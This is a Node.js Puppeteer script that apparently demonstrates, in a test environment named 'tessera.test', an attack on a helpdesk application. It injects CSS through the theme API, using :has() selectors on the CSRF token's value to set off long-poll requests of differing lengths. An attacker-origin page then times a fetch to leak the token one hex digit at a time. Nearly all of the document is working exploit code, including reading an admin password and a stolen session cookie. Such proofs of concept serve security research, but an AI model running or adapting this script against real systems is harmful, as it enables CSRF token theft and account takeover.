const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const HEX = '0123456789abcdef';

function setTheme(primary, surface) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary, surface });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(body);
  });
}
const baseTimeout = 500, step = 160;
const T = d => baseTimeout + step * d;
const holdCSS = `red;background-image:${Array.from({ length: 5 }, (_, i) => `url(/api/live/poll?timeout=6000&a=${i})`).join(',')};`;
function probeCSS(prefix) {
  let css = 'red;';
  for (let d = 0; d < 16; d++) {
    css += `&:has(input[name="_csrf"][value^="${prefix}${HEX[d]}"]){background-image:url(/api/live/poll?timeout=${T(d)}&d=${d})}`;
  }
  return css;
}
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const real = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const attacker = await browser.newPage(); await attacker.goto(FILES + '/');

  async function measure(prefix) {
    await setTheme(probeCSS(prefix), holdCSS);
    const r = await attacker.evaluate(async ({ helpdesk, waitMs }) => {
      const w = window.open(helpdesk + '/settings', 'p');
      await new Promise(r => setTimeout(r, waitMs));
      const t0 = performance.now();
      let finished = -1;
      const p = fetch(`${helpdesk}/api/live/poll?timeout=0&t=${Date.now()}`, { mode: 'no-cors', credentials: 'include' })
        .catch(() => {}).then(() => { finished = performance.now() - t0; });
      await Promise.race([p, new Promise(r => setTimeout(r, 4000))]);
      if (w) w.close();
      return Math.round(finished < 0 ? 4000 : finished);
    }, { helpdesk: HELPDESK, waitMs: 350 });
    return r;
  }
  const cssLen = probeCSS('0'.repeat(31)).length;
  console.log('real token prefix:', real, 'probe css length (worst):', cssLen);
  let prefix = '';
  const started = Date.now();
  for (let i = 0; i < 8; i++) {
    const ms = await measure(prefix);
    const d = Math.round((ms - 120 + 0) / step);
    const guess = HEX[Math.max(0, Math.min(15, d))];
    console.log(`pos ${i}: latency ${ms}ms -> guess ${guess} (expected ${real[i]}), total ${((Date.now() - started) / 1000).toFixed(1)}s`);
    prefix += guess;
  }
  console.log('leaked prefix:', prefix, 'real:', real.slice(0, 8));
  await browser.close();
})();
